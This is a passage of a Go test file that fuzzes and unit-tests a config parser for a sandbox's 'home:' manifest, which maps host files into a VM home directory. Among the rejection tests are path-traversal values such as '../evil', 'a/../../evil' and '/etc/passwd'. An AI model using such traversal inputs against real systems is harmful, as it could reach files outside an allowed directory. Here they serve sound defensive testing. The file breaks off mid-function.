package homeconfig

import (
	"errors"
	"fmt"
	"io/fs"
	"math"
	"os"
	"path/filepath"
	"reflect"
	"strconv"
	"strings"
	"testing"

	"github.com/google/go-cmp/cmp"
	"github.com/stretchr/testify/require"
	"github.com/titanous/json5"

	"github.com/inoio/agents-sandbox/internal/configpaths"
	"github.com/inoio/agents-sandbox/internal/configpaths/configpathstest"
	"github.com/inoio/agents-sandbox/internal/projectguard"
	"github.com/inoio/agents-sandbox/internal/testutil"
)

// FuzzParseHomeSection drives arbitrary config-file bytes (YAML/JSON) through
// the user-controlled "home:" manifest parser. It must never panic on hostile
// or malformed input (a crash here breaks `run` for a user with a bad config),
// and it must never report an error alongside a manifest.
func FuzzParseHomeSection(f *testing.F) {
	f.Add([]byte("home:\n  ~/.gitconfig: /host/gitconfig\n"))
	f.Add([]byte("home:\n  ~/.ssh: {source: /host/ssh, hook: copy}\n"))
	f.Add([]byte("home: {}\n"))
	f.Add([]byte("home: ~/.x\n"))
	f.Add([]byte("home: []\n"))
	f.Add([]byte("home:\n  1: /host\n"))
	f.Add([]byte("{}"))
	f.Add([]byte(""))
	f.Add([]byte("not: valid: yaml: ["))
	f.Add([]byte("home:\n\tx: y\n"))
	f.Add([]byte("home:\n  a: !!binary aGk=\n"))

	f.Fuzz(func(t *testing.T, data []byte) {
		manifest, _, err := ParseHomeSection(data, "fuzz.yaml")
		if err != nil && manifest != nil {
			t.Fatalf("ParseHomeSection(%q) returned an error and a non-nil manifest", data)
		}
	})
}

func TestParseHomeSectionErrorKeepsPresentFalse(t *testing.T) {
	if _, has, err := ParseHomeSection([]byte("a: ["), "config.yaml"); err == nil || has {
		t.Errorf("unmarshal error: has=%v err=%v, want has=false with an error", has, err)
	}
	if m, has, err := ParseHomeSection([]byte("home: 42\n"), "config.yaml"); err == nil || has || m != nil {
		t.Errorf("home-not-a-map: has=%v m=%v err=%v, want has=false m=nil with an error", has, m, err)
	}
}

func TestParseHomeSectionNoHomeKeyNonNilManifest(t *testing.T) {
	m, has, err := ParseHomeSection([]byte("cpus: 2\n"), "config.yaml")
	if err != nil || has {
		t.Fatalf("ParseHomeSection: has=%v err=%v", has, err)
	}
	if m == nil {
		t.Error("expected a non-nil empty manifest")
	}
}

func TestParseHomeSectionNilHomeNonNilManifest(t *testing.T) {
	m, has, err := ParseHomeSection([]byte("home:\n"), "config.yaml")
	if err != nil || !has {
		t.Fatalf("ParseHomeSection: has=%v err=%v", has, err)
	}
	if m == nil {
		t.Error("expected a non-nil manifest for a nil home value")
	}
}

// TestParseHomeSectionRejectsInvalidEntries pins the manifest's shape rules:
// home must be a map, an entry is a source string or a map whose source, hook,
// detached, and order fields are typed, the hook phase is startup/docker/ready,
// and root/keep-login are booleans. Each refusal names the file and the entry.
func TestParseHomeSectionRejectsInvalidEntries(t *testing.T) {
	cases := []struct {
		name string
		data string
		want string
	}{
		{"home not a map", "home: 42\n", `parse config.yaml: home must be a map of target to source`},
		{
			"non-string source",
			"home:\n  .x:\n    source: 42\n",
			`parse config.yaml entry ".x": source must be a string`,
		},
		{"non-string hook", "home:\n  .x:\n    hook: 42\n", `parse config.yaml entry ".x": hook must be a string`},
		{
			"unknown hook",
			"home:\n  .x:\n    source: x\n    hook: boot\n",
			`entry ".x": hook must be "startup", "docker", or "ready", got "boot"`,
		},
		{
			"non-boolean root",
			"home:\n  .x:\n    source: x\n    hook: startup\n    root: yes\n",
			`entry ".x": root must be a boolean`,
		},
		{
			"non-boolean detached",
			"home:\n  .x:\n    source: x\n    hook: startup\n    detached: yes\n",
			`entry ".x": detached must be a boolean`,
		},
		{
			"fractional order",
			"home:\n  .x:\n    source: x\n    hook: startup\n    order: 1.5\n",
			`entry ".x": order must be an integer`,
		},
		{
			"string order",
			"home:\n  .x:\n    source: x\n    hook: startup\n    order: ten\n",
			`entry ".x": order must be an integer`,
		},
		{
			"uint64 order above int range",
			"home:\n  .x:\n    source: x\n    hook: startup\n    order: 18446744073709551615\n",
			`entry ".x": order must be an integer`,
		},
		{
			"detached without hook",
			"home:\n  .x:\n    source: x\n    detached: true\n",
			`entry ".x": detached requires hook`,
		},
		{
			"order without hook",
			"home:\n  .x:\n    source: x\n    order: 1\n",
			`entry ".x": order requires hook`,
		},
		{"scalar value", "home:\n  .x: 42\n", `entry ".x": unsupported value type int`},
		{"list value", "home:\n  .x:\n    - a\n    - b\n", `entry ".x": unsupported value type []interface {}`},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			_, _, err := ParseHomeSection([]byte(tc.data), "config.yaml")
			if err == nil || !strings.Contains(err.Error(), tc.want) {
				t.Fatalf("ParseHomeSection error = %v, want %q", err, tc.want)
			}
		})
	}
}

func TestParseHomeSectionNilEntryIsEmpty(t *testing.T) {
	data := []byte("home:\n  .x:\n")
	m, has, err := ParseHomeSection(data, "config.yaml")
	if err != nil {
		t.Fatalf("ParseHomeSection: %v", err)
	}
	if !has {
		t.Fatal("expected has=true")
	}
	if e, ok := m[".x"]; !ok || e != (Entry{}) {
		t.Errorf("expected empty Entry for nil value, got %v", m[".x"])
	}
}

func TestParseHomeSectionUnknownTopLevelKeyType(t *testing.T) {
	// A top-level target that is not a string still parses into the manifest
	// keyed by its string form; only the value type is validated.
	data := []byte("home:\n  42: value\n")
	m, has, err := ParseHomeSection(data, "config.yaml")
	if err != nil {
		t.Fatalf("ParseHomeSection: %v", err)
	}
	if !has {
		t.Fatal("expected has=true")
	}
	if _, ok := m["42"]; !ok {
		t.Errorf("expected target 42 to be present, got %v", m)
	}
}

func TestParseHomeSectionJSON(t *testing.T) {
	data := []byte(`{"home": {".gitconfig": "", ".config/tool/cfg.toml": "./tool/cfg.toml"}}`)
	m, has, err := ParseHomeSection(data, "config.json")
	if err != nil {
		t.Fatalf("ParseHomeSection: %v", err)
	}
	if !has {
		t.Fatal("expected has=true")
	}
	want := Manifest{
		".gitconfig":            Entry{Source: ""},
		".config/tool/cfg.toml": Entry{Source: "./tool/cfg.toml"},
	}
	if diff := cmp.Diff(want, m); diff != "" {
		t.Errorf("got %v, want %v (-want +got):\n%s", m, want, diff)
	}
}

func TestParseHomeSection(t *testing.T) {
	data := []byte("home:\n  .gitconfig:\n  .config/tool/cfg.toml: ./tool/cfg.toml\n")
	m, has, err := ParseHomeSection(data, "config.yaml")
	if err != nil {
		t.Fatalf("ParseHomeSection: %v", err)
	}
	if !has {
		t.Fatal("expected has=true")
	}
	want := Manifest{
		".gitconfig":            Entry{Source: ""},
		".config/tool/cfg.toml": Entry{Source: "./tool/cfg.toml"},
	}
	if diff := cmp.Diff(want, m); diff != "" {
		t.Errorf("got %v, want %v (-want +got):\n%s", m, want, diff)
	}
}

func TestParseHomeSectionNoHomeKey(t *testing.T) {
	data := []byte("cpus: 2\nmemory: 4G\n")
	m, has, err := ParseHomeSection(data, "config.yaml")
	if err != nil {
		t.Fatalf("ParseHomeSection: %v", err)
	}
	if has {
		t.Error("expected has=false when no home key")
	}
	if len(m) != 0 {
		t.Errorf("expected empty manifest, got %v", m)
	}
}

func TestParseHomeSectionEmptyHomeKey(t *testing.T) {
	data := []byte("home:\n")
	m, has, err := ParseHomeSection(data, "config.yaml")
	if err != nil {
		t.Fatalf("ParseHomeSection: %v", err)
	}
	if !has {
		t.Error("expected has=true for an empty home key")
	}
	if len(m) != 0 {
		t.Errorf("expected empty manifest, got %v", m)
	}
}

func TestParseHomeSectionStructuredEntry(t *testing.T) {
	data := []byte("home:\n  .vpn/connect.sh:\n    source: vpn/connect.sh\n    hook: startup\n    root: true\n")
	m, has, err := ParseHomeSection(data, "config.yaml")
	if err != nil {
		t.Fatalf("ParseHomeSection: %v", err)
	}
	if !has {
		t.Fatal("expected has=true")
	}
	want := Manifest{
		".vpn/connect.sh": Entry{Source: "vpn/connect.sh", Hook: "startup", Root: true},
	}
	if diff := cmp.Diff(want, m); diff != "" {
		t.Errorf("got %v, want %v (-want +got):\n%s", m, want, diff)
	}
}

func TestParseHomeSectionStructuredHookOptions(t *testing.T) {
	t.Run("yaml", func(t *testing.T) {
		data := []byte("home:\n" +
			"  .vpn/connect.sh:\n" +
			"    source: vpn/connect.sh\n" +
			"    hook: docker\n" +
			"    detached: true\n" +
			"    order: 10\n" +
			"    root: true\n")
		m, has, err := ParseHomeSection(data, "config.yaml")
		if err != nil {
			t.Fatalf("ParseHomeSection: %v", err)
		}
		if !has {
			t.Fatal("expected has=true")
		}
		want := Manifest{
			".vpn/connect.sh": Entry{
				Source:   "vpn/connect.sh",
				Hook:     HookPhaseDocker,
				Root:     true,
				Detached: true,
				Order:    10,
			},
		}
		if diff := cmp.Diff(want, m); diff != "" {
			t.Errorf("got %v, want %v (-want +got):\n%s", m, want, diff)
		}
	})

	t.Run("json whole number order", func(t *testing.T) {
		data := []byte(
			`{"home":{".vpn/connect.sh":{"source":"vpn/connect.sh","hook":"ready","detached":true,"order":10}}}`,
		)
		m, has, err := ParseHomeConfig("config.json", data)
		if err != nil {
			t.Fatalf("ParseHomeConfig: %v", err)
		}
		if !has {
			t.Fatal("expected has=true")
		}
		want := Manifest{
			".vpn/connect.sh": Entry{
				Source:   "vpn/connect.sh",
				Hook:     HookPhaseReady,
				Detached: true,
				Order:    10,
			},
		}
		if diff := cmp.Diff(want, m); diff != "" {
			t.Errorf("got %v, want %v (-want +got):\n%s", m, want, diff)
		}
	})

	t.Run("json exact integer order", func(t *testing.T) {
		for _, tc := range []struct {
			literal string
			want    int
		}{
			{literal: strconv.Itoa(math.MaxInt64), want: math.MaxInt64},
			{literal: "9007199254740993", want: 9007199254740993},
			{literal: "9007199254740993e0", want: 9007199254740993},
		} {
			data := []byte(fmt.Sprintf(
				`{"home":{".x":{"source":"x","hook":"startup","order":%s}}}`, tc.literal,
			))
			m, has, err := ParseHomeConfig("config.json", data)
			if err != nil {
				t.Fatalf("ParseHomeConfig(order=%s): %v", tc.literal, err)
			}
			if !has {
				t.Fatalf("order=%s: expected has=true", tc.literal)
			}
			if got := m[".x"].Order; got != tc.want {
				t.Errorf("order=%s: got %d, want %d", tc.literal, got, tc.want)
			}
		}
	})
}

func TestParseHomeConfigRejectsOutOfRangeOrder(t *testing.T) {
	for _, tc := range []struct {
		name      string
		data      string
		wantError string
	}{
		{
			name:      "at 2^63",
			data:      `{"home":{".x":{"source":"x","hook":"startup","order":9223372036854775808}}}`,
			wantError: `entry ".x": order must be an integer`,
		},
		{
			name:      "below int64 range",
			data:      `{"home":{".x":{"source":"x","hook":"startup","order":-1e19}}}`,
			wantError: `entry ".x": order must be an integer`,
		},
		{
			name:      "below int64 literal",
			data:      `{"home":{".x":{"source":"x","hook":"startup","order":-9223372036854775809}}}`,
			wantError: `entry ".x": order must be an integer`,
		},
		{
			name:      "above uint64 range",
			data:      `{"home":{".x":{"source":"x","hook":"startup","order":1e20}}}`,
			wantError: `entry ".x": order must be an integer`,
		},
		{
			name: "dot only",
			data: `{"home":{".x":{"source":"x","hook":"startup","order":.}}}`,
		},
		{
			name:      "fractional",
			data:      `{"home":{".x":{"source":"x","hook":"startup","order":1.5}}}`,
			wantError: `entry ".x": order must be an integer`,
		},
		{
			name:      "fractional rounding to whole float",
			data:      `{"home":{".x":{"source":"x","hook":"startup","order":1.0000000000000001}}}`,
			wantError: `entry ".x": order must be an integer`,
		},
		{
			name:      "NaN",
			data:      `{"home":{".x":{"source":"x","hook":"startup","order":NaN}}}`,
			wantError: `entry ".x": order must be an integer`,
		},
		{
			name:      "positive infinity",
			data:      `{"home":{".x":{"source":"x","hook":"startup","order":Infinity}}}`,
			wantError: `entry ".x": order must be an integer`,
		},
		{
			name:      "negative infinity",
			data:      `{"home":{".x":{"source":"x","hook":"startup","order":-Infinity}}}`,
			wantError: `entry ".x": order must be an integer`,
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			_, _, err := ParseHomeConfig("config.json", []byte(tc.data))
			if err == nil {
				t.Fatal("ParseHomeConfig = nil error, want an out-of-range order refusal")
			}
			if tc.wantError != "" && !strings.Contains(err.Error(), tc.wantError) {
				t.Fatalf("ParseHomeConfig error = %v, want %q", err, tc.wantError)
			}
		})
	}
}

func TestParseOrderField(t *testing.T) {
	cases := []struct {
		name    string
		value   any
		want    int
		wantErr bool
	}{
		{name: "int", value: 7, want: 7},
		{name: "int zero", value: 0, want: 0},
		{name: "int64 min", value: int64(math.MinInt64), want: math.MinInt64},
		{name: "int64 max", value: int64(math.MaxInt64), want: math.MaxInt64},
		{name: "uint64 max int", value: uint64(math.MaxInt64), want: math.MaxInt64},
		{name: "uint64 above max int", value: uint64(math.MaxInt64) + 1, wantErr: true},
		{name: "uint64 max", value: uint64(math.MaxUint64), wantErr: true},
		{name: "whole float", value: 10.0, wantErr: true},
		{name: "negative whole float", value: -3.0, wantErr: true},
		{name: "float min int64", value: float64(math.MinInt64), wantErr: true},
		{name: "float max below 2^63", value: math.Nextafter(math.Ldexp(1, 63), 0), wantErr: true},
		{name: "fractional float", value: 1.5, wantErr: true},
		{name: "negative fractional float", value: -0.5, wantErr: true},
		{name: "NaN", value: math.NaN(), wantErr: true},
		{name: "positive infinity", value: math.Inf(1), wantErr: true},
		{name: "negative infinity", value: math.Inf(-1), wantErr: true},
		{name: "float below int64 min", value: -math.Ldexp(1, 64), wantErr: true},
		{name: "float at 2^63", value: math.Ldexp(1, 63), wantErr: true},
		{name: "float above 2^63", value: math.Ldexp(1, 64), wantErr: true},
		{name: "unsupported string", value: "10", wantErr: true},
		{name: "unsupported bool", value: true, wantErr: true},
		{name: "unsupported nil", value: nil, wantErr: true},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got, err := parseOrderField(map[string]any{"order": tc.value})
			if tc.wantErr {
				if err == nil || err.Error() != "order must be an integer" {
					t.Fatalf("parseOrderField(%v) error = %v, want order must be an integer", tc.value, err)
				}
				if got != 0 {
					t.Errorf("parseOrderField(%v) = %d, want 0 on error", tc.value, got)
				}
				return
			}
			if err != nil {
				t.Fatalf("parseOrderField(%v): %v", tc.value, err)
			}
			if got != tc.want {
				t.Errorf("parseOrderField(%v) = %d, want %d", tc.value, got, tc.want)
			}
		})
	}
}

func TestParseHomeSectionSyntaxErrorIsFriendly(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.yaml")
	data := []byte("home:\n  .gitconfig:\n    source: [\n")
	_, _, err := ParseHomeSection(data, path)
	if err == nil {
		t.Fatal("expected error for malformed home section")
	}
	for _, want := range []string{path, "invalid YAML", "line"} {
		if !strings.Contains(err.Error(), want) {
			t.Errorf("error %q does not mention %q", err, want)
		}
	}
}

// TestReadHomeFromConfigDirNoConfigNonNilManifest pins that a directory
// without a config file has no home section and an empty, non-nil manifest.
func TestReadHomeFromConfigDirNoConfigNonNilManifest(t *testing.T) {
	m, has, err := ReadHomeFromConfigDir(t.TempDir())
	if err != nil || has {
		t.Fatalf("ReadHomeFromConfigDir: has=%v err=%v", has, err)
	}
	if m == nil || len(m) != 0 {
		t.Errorf("manifest = %v, want a non-nil empty manifest", m)
	}
}

func TestReadHomeFromConfigDirReadErrorKeepsPresentFalse(t *testing.T) {
	dir := t.TempDir()
	if err := os.MkdirAll(filepath.Join(dir, "config.yaml"), 0o755); err != nil {
		t.Fatal(err)
	}
	_, has, err := ReadHomeFromConfigDir(dir)
	if err == nil || has {
		t.Fatalf("read error: has=%v err=%v, want has=false with an error", has, err)
	}
	if _, ok := errors.AsType[*fs.PathError](err); !ok {
		t.Errorf("expected the wrapped *fs.PathError, got %v", err)
	}
}

func TestReadHomeFromConfigDirPropagatesHomeSectionError(t *testing.T) {
	dir := t.TempDir()
	testutil.WriteFile(t, dir, "config.yaml", "home:\n  .x: 42\n")
	_, has, err := ReadHomeFromConfigDir(dir)
	if err == nil || has {
		t.Fatalf("ReadHomeFromConfigDir: has=%v err=%v, want an error with has=false", has, err)
	}
	want := `parse ` + filepath.Join(dir, "config.yaml") + ` entry ".x": unsupported value type int`
	if diff := cmp.Diff(want, err.Error()); diff != "" {
		t.Errorf("ReadHomeFromConfigDir error (-want +got):\n%s", diff)
	}
}

// TestReadHomeFromConfigDirReadsEveryFormat pins that the home section is read
// from a YAML, JSON, JSON5 or JSONC config, comments and trailing commas
// included.
func TestReadHomeFromConfigDirReadsEveryFormat(t *testing.T) {
	cases := []struct {
		file    string
		content string
	}{
		{"config.yaml", "home:\n  .gitconfig:\n"},
		{"config.json", `{"home":{".gitconfig":""}}`},
		{"config.json5", "{\n\t// json5 comment\n\t\"home\": {\".gitconfig\": \"\"},\n\t\"cpus\": 2,\n}"},
		{"config.jsonc", "{\n\t// a comment line\n\t\"home\": {\".gitconfig\": \"\"},\n}"},
	}
	for _, tc := range cases {
		t.Run(tc.file, func(t *testing.T) {
			dir := t.TempDir()
			testutil.WriteFile(t, dir, tc.file, tc.content)
			m, has, err := ReadHomeFromConfigDir(dir)
			if err != nil || !has {
				t.Fatalf("ReadHomeFromConfigDir: has=%v err=%v", has, err)
			}
			if e, ok := m[".gitconfig"]; !ok || e != (Entry{}) {
				t.Errorf("manifest = %v, want an empty .gitconfig entry", m)
			}
		})
	}
}

func TestReadHomeFromConfigDirJSON5ParseErrorKeepsPresentFalse(t *testing.T) {
	dir := t.TempDir()
	testutil.WriteFile(t, dir, "config.json5", `{"cpus": }`)
	_, has, err := ReadHomeFromConfigDir(dir)
	if err == nil || has {
		t.Fatalf("json5 parse error: has=%v err=%v", has, err)
	}
	if _, ok := errors.AsType[*json5.SyntaxError](err); !ok {
		t.Errorf("expected the wrapped *json5.SyntaxError, got %v", err)
	}
}

func TestReadHomeFromConfigDirJSONIsJSON5Lenient(t *testing.T) {
	dir := t.TempDir()
	testutil.WriteFile(t, dir, "config.json", "{\n  // a comment\n  \"home\": {\".gitconfig\": \"\"},\n}")
	m, has, err := ReadHomeFromConfigDir(dir)
	if err != nil || !has {
		t.Fatalf("ReadHomeFromConfigDir: has=%v err=%v", has, err)
	}
	if e, ok := m[".gitconfig"]; !ok || e != (Entry{}) {
		t.Errorf("manifest = %v, want an empty .gitconfig entry", m)
	}
}

func TestReadHomeFromConfigDirConfigWithoutHomeKey(t *testing.T) {
	dir := t.TempDir()
	testutil.WriteFile(t, dir, "config.yaml", "cpus: 2\n")
	m, has, err := ReadHomeFromConfigDir(dir)
	if err != nil {
		t.Fatalf("ReadHomeFromConfigDir: %v", err)
	}
	if has {
		t.Error("expected has=false when config has no home key")
	}
	if len(m) != 0 {
		t.Errorf("expected empty manifest, got %v", m)
	}
}

func TestParseEntrySuccessPaths(t *testing.T) {
	if e, err := parseEntry(map[string]any{"source": "x"}); err != nil || e != (Entry{Source: "x"}) {
		t.Errorf("source-only entry: e=%+v err=%v", e, err)
	}
	if e, err := parseEntry(nil); err != nil || e != (Entry{}) {
		t.Errorf("nil entry: e=%+v err=%v", e, err)
	}
	if e, err := parseEntry("x"); err != nil || e != (Entry{Source: "x"}) {
		t.Errorf("string entry: e=%+v err=%v", e, err)
	}
	if e, err := parseEntry(map[string]any{"source": "x", "hook": "startup", "root": true}); err != nil ||
		e != (Entry{Source: "x", Hook: "startup", Root: true}) {
		t.Errorf("full entry: e=%+v err=%v", e, err)
	}
	if e, err := parseEntry(map[string]any{"source": "x", "keep-login": true}); err != nil ||
		e != (Entry{Source: "x", KeepLogin: true}) {
		t.Errorf("keep-login entry: e=%+v err=%v", e, err)
	}
}

func TestParseEntryRejectsAMistypedField(t *testing.T) {
	for field, value := range map[string]any{"source": 1, "hook": true, "root": "yes", "keep-login": "yes"} {
		_, err := parseEntry(map[string]any{field: value})
		if err == nil || !strings.Contains(err.Error(), field+" must be") {
			t.Errorf("%s: err = %v, want a type error naming the field", field, err)
		}
	}
}

func TestBuildHomeFilesWithModesCarriesKeepLogin(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()
	testutil.WritePath(t, filepath.Join(proj, "auth.json"), "{}")
	testutil.WritePath(t, filepath.Join(proj, "rc"), "x")
	writeHomeConfig(t, proj, ".codex/auth.json:\n  source: auth.json\n  keep-login: true\n.rc: rc\n")

	files, _, _, err := BuildHomeFilesWithModes([]string{user, proj}, vmHome, nil)
	if err != nil {
		t.Fatalf("BuildHomeFilesWithModes: %v", err)
	}
	if !files["/home/dev/.codex/auth.json"].KeepLogin {
		t.Error("the keep-login entry lost its flag")
	}
	if files["/home/dev/.rc"].KeepLogin {
		t.Error("a plain entry gained keep-login")
	}
}

func TestLoadLayersErrorKeepsHasFalse(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()
	writeHomeConfig(t, user, ".gitconfig:\n  source: [\n")
	if _, has, err := LoadLayers([]string{user, proj}); err == nil || has {
		t.Errorf("LoadLayers: has=%v err=%v, want has=false with an error", has, err)
	}
}

func TestLoadLayersRejectsInvalidUserManifest(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()
	writeHomeConfig(t, user, ".gitconfig:\n  source: [\n")
	if _, _, err := LoadLayers([]string{user, proj}); err == nil {
		t.Fatal("expected an error for an invalid user manifest")
	}
}

func TestLoadLayersPerDirResolution(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()
	writeHomeConfig(t, user, ".gitconfig:\n")
	writeHomeConfig(t, proj, ".config/tool/cfg.toml: ./tool/cfg.toml\n")

	layers, has, err := LoadLayers([]string{user, proj})
	if err != nil {
		t.Fatalf("LoadLayers: %v", err)
	}
	if !has {
		t.Fatal("expected has=true")
	}
	if len(layers) != 2 {
		t.Fatalf("expected 2 layers, got %d", len(layers))
	}
	if layers[0].Dir != user || layers[1].Dir != proj {
		t.Errorf("layer dirs = %q, %q; want %q, %q", layers[0].Dir, layers[1].Dir, user, proj)
	}
}

func TestLoadLayersNoManifestHasFalse(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()
	layers, has, err := LoadLayers([]string{user, proj})
	if err != nil {
		t.Fatalf("LoadLayers: %v", err)
	}
	if has {
		t.Error("expected has=false when no manifest exists")
	}
	pairs, err := DescribeLayers(layers, vmHome, nil)
	if err != nil {
		t.Fatalf("DescribeLayers: %v", err)
	}
	if len(pairs) != 0 {
		t.Errorf("expected no pairs, got %d", len(pairs))
	}
}

func TestLoadLayersEmptyManifestHasTrue(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()
	writeHomeConfig(t, user, "")
	layers, has, err := LoadLayers([]string{user, proj})
	if err != nil {
		t.Fatalf("LoadLayers: %v", err)
	}
	if !has {
		t.Error("expected has=true when an (empty) manifest exists")
	}
	pairs, err := DescribeLayers(layers, vmHome, nil)
	if err != nil {
		t.Fatalf("DescribeLayers: %v", err)
	}
	if len(pairs) != 0 {
		t.Errorf("expected no pairs, got %d", len(pairs))
	}
}

func TestResolveSourceEmptyFallsBackToTarget(t *testing.T) {
	configpathstest.WithMockConfigPaths(t)
	home, err := configpaths.Get().UserHomeDir()
	if err != nil {
		t.Fatal(err)
	}
	got := ResolveManifestSource(".gitconfig", "", "/tmp/mf")
	if want := filepath.Join(home, ".gitconfig"); got != want {
		t.Errorf("empty source = %q, want %q", got, want)
	}
}

func TestResolveSourceAbsolute(t *testing.T) {
	got := ResolveManifestSource(".x", "/etc/foo", "/tmp/mf")
	if got != "/etc/foo" {
		t.Errorf("expected absolute source, got %q", got)
	}
}

func TestResolveSourceTilde(t *testing.T) {
	configpathstest.WithMockConfigPaths(t)
	home, err := configpaths.Get().UserHomeDir()
	if err != nil {
		t.Fatal(err)
	}
	got := ResolveManifestSource(".x", "~/bar", "/tmp/mf")
	if want := filepath.Join(home, "bar"); got != want {
		t.Errorf("~ source = %q, want %q", got, want)
	}
}

func TestResolveSourceRelativeToManifestDir(t *testing.T) {
	got := ResolveManifestSource(".x", "tool/cfg.toml", "/home/u/dotfiles")
	if got != "/home/u/dotfiles/tool/cfg.toml" {
		t.Errorf("expected manifest-dir-relative source, got %q", got)
	}
}

func TestResolveVMTargetExactDotDotReportsEscape(t *testing.T) {
	_, err := ResolveVMTarget(vmHome, "..", nil)
	if err == nil || !strings.Contains(err.Error(), "escapes") {
		t.Errorf("ResolveVMTarget(\"..\") error = %v, want an escape error", err)
	}
}

func TestResolveVMTargetDotIsHome(t *testing.T) {
	got, err := ResolveVMTarget(vmHome, ".", nil)
	if err != nil {
		t.Fatalf("ResolveVMTarget(\".\"): %v", err)
	}
	if got != vmHome {
		t.Errorf("ResolveVMTarget(\".\") = %q, want %q", got, vmHome)
	}
}

func TestErrorMessagesMentionRelevantTarget(t *testing.T) {
	cases := []struct {
		name string
		run  func() error
		want string
	}{
		{
			"empty target",
			func() error {
				_, err := ResolveVMTarget(vmHome, "", nil)
				return err
			},
			"must not be empty",
		},
		{
			"absolute target",
			func() error {
				_, err := ResolveVMTarget(vmHome, "/etc/passwd", nil)
				return err
			},
			"must be relative",
		},
		{
			"traversal",
			func() error {
				_, err := ResolveVMTarget(vmHome, "../evil", nil)
				return err
			},
			"escapes",
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			err := tc.run()
			if err == nil {
				t.Fatal("expected an error")
			}
			if !strings.Contains(err.Error(), tc.want) {
				t.Errorf("error %q does not mention %q", err, tc.want)
			}
		})
	}
}

// TestResolveVMTargetRootBaseFailsContainment pins the final containment guard:
// with a root home base the separator-prefixed comparison rejects the joined
// path instead of returning it.
func TestResolveVMTargetRootBaseFailsContainment(t *testing.T) {
	if _, err := ResolveVMTarget("/", "etc", nil); err == nil {
		t.Error("a root home base must fail the containment guard rather than return a path")
	}
}

func TestResolveVMTargetValid(t *testing.T) {
	got, err := ResolveVMTarget(vmHome, ".config/tool/cfg.toml", nil)
	if err != nil {
		t.Fatalf("ResolveVMTarget: %v", err)
	}
	if got != "/home/dev/.config/tool/cfg.toml" {
		t.Errorf("unexpected vm target, got %q", got)
	}
}

func TestResolveVMTargetRejectsTraversal(t *testing.T) {
	for _, bad := range []string{"..", "../evil", "a/../../evil", "/etc/passwd", ""} {
		if _, err := ResolveVMTarget(vmHome, bad, nil); err == nil {
			t.Errorf("expected error for target %q", bad)
		}
	}
}

func TestResolveVMTargetRejectsTilde(t *testing.T) {
	for _, bad := range []string{"~fdsa", "~/fdsa", "~/", "~"} {
		if _, err := ResolveVMTarget(vmHome, bad, nil); err == nil {
			t.Errorf("expected error for target %q", bad)
		}
	}
}

func TestResolveVMTargetReservedPath(t *testing.T) {
	_, err := ResolveVMTarget(vmHome, ".config/opencode/opencode.jsonc", []string{".config/opencode/opencode.jsonc"})
	if err == nil {
		t.Error("expected error for a target listed in reserved")
	}
}

func TestResolveVMTargetEmptyReservedAcceptsAnyPath(t *testing.T) {
	// A previously-reserved opencode path is accepted when reserved is empty,
	// so callers without a reserved merged-config path can provision it.
	got, err := ResolveVMTarget(vmHome, ".config/opencode/opencode.jsonc", nil)
	if err != nil {
		t.Fatalf("ResolveVMTarget with empty reserved: %v", err)
	}
	if got != "/home/dev/.config/opencode/opencode.jsonc" {
		t.Errorf("unexpected vm target, got %q", got)
	}
}

func TestResolveVMTargetRejectsReservedNonCanonicalSpellings(t *testing.T) {
	reserved := []string{".config/opencode/opencode.jsonc"}
	for _, bad := range []string{
		"./.config/opencode/opencode.jsonc",
		".config/opencode//opencode.jsonc",
		".config/opencode/./opencode.jsonc",
	} {
		if _, err := ResolveVMTarget(vmHome, bad, reserved); err == nil {
			t.Errorf("expected error for reserved opencode.json spelled %q", bad)
		}
	}
}

func TestResolveVMTargetAcceptsNonMatchingReservedSpelling(t *testing.T) {
	// The comparison is on the cleaned target, so a different path is accepted.
	got, err := ResolveVMTarget(vmHome, ".config/opencode/opencode.json", []string{".config/opencode/opencode.jsonc"})
	if err != nil {
		t.Fatalf("ResolveVMTarget: %v", err)
	}
	if got != "/home/dev/.config/opencode/opencode.json" {
		t.Errorf("unexpected vm target, got %q", got)
	}
}

// TestBuildHomeFilesMergesDirsInOrder pins that the dirs slice is an ordered
// layer chain: later dirs override earlier ones per target.
func TestBuildHomeFilesMergesDirsInOrder(t *testing.T) {
	configpathstest.WithMockConfigPaths(t)
	generic := t.TempDir()
	perSlug := t.TempDir()
	project := t.TempDir()
	for _, dir := range []string{generic, perSlug, project} {
		testutil.WriteFile(t, dir, "toolrc", filepath.Base(dir))
		writeHomeConfig(t, dir, ".toolrc: toolrc\n")
	}

	files, _, _, err := BuildHomeFilesWithModes([]string{generic, perSlug, project}, vmHome, nil)
	if err != nil {
		t.Fatalf("BuildHomeFilesWithModes: %v", err)
	}
	if got, want := string(files["/home/dev/.toolrc"].Data), filepath.Base(project); got != want {
		t.Errorf(".toolrc content = %q, want the last layer %q", got, want)
	}
}

func TestBuildHomeFilesEmptyManifestContract(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()

	files, _, has, err := BuildHomeFilesWithModes([]string{user, proj}, vmHome, nil)
	if err != nil || has {
		t.Fatalf("no manifest: has=%v err=%v", has, err)
	}
	if files == nil {
		t.Error("expected a non-nil files map when no manifest exists")
	}

	testutil.WriteFile(t, user, "config.yaml", "home: {}\n")
	files, _, has, err = BuildHomeFilesWithModes([]string{user, proj}, vmHome, nil)
	if err != nil || !has {
		t.Fatalf("empty home key: has=%v err=%v, want has=true", has, err)
	}
	if files == nil {
		t.Error("expected a non-nil files map for an empty manifest")
	}
	if len(files) != 0 {
		t.Errorf("expected no files, got %v", files)
	}
}

func TestBuildHomeFilesInvalidTargetKeepsHasFalse(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()
	writeHomeConfig(t, user, "../evil: foo\n")
	if _, _, has, err := BuildHomeFilesWithModes([]string{user, proj}, vmHome, nil); err == nil || has {
		t.Errorf("invalid target: has=%v err=%v, want has=false with an error", has, err)
	}
}

func TestBuildHomeFilesReportsAllMissingSources(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()
	writeHomeConfig(t, user, ""+
